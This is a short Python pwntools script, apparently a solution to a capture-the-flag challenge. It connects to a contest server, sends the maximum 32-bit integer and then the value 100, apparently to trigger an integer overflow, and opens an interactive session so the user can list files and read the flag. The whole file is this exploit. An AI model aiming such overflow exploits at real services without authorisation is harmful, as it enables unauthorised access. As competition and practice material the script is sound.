#run ls and then cat on the flag

from pwn import *

# Connection details
HOST = 'svtctf.m0lecon.it'
PORT = 13470  # modify the port based on the instance for the attack

# Establish connection
io = remote(HOST, PORT)

# Interact with the service
print(io.recvuntil(b'', timeout=2).decode())

max_int = 2**31 - 1 # maximum value

payload = str(max_int).encode() + b"\n"
io.sendline(payload)

print(io.recvuntil(b'', timeout=2).decode())

payload = str(100).encode() + b"\n"
io.sendline(payload)

# Interactive mode (optional - comment out if you want to script everything)
io.interactive()

# Or continue with your custom payload logic
# response = io.recvline()
# print(response)

io.close()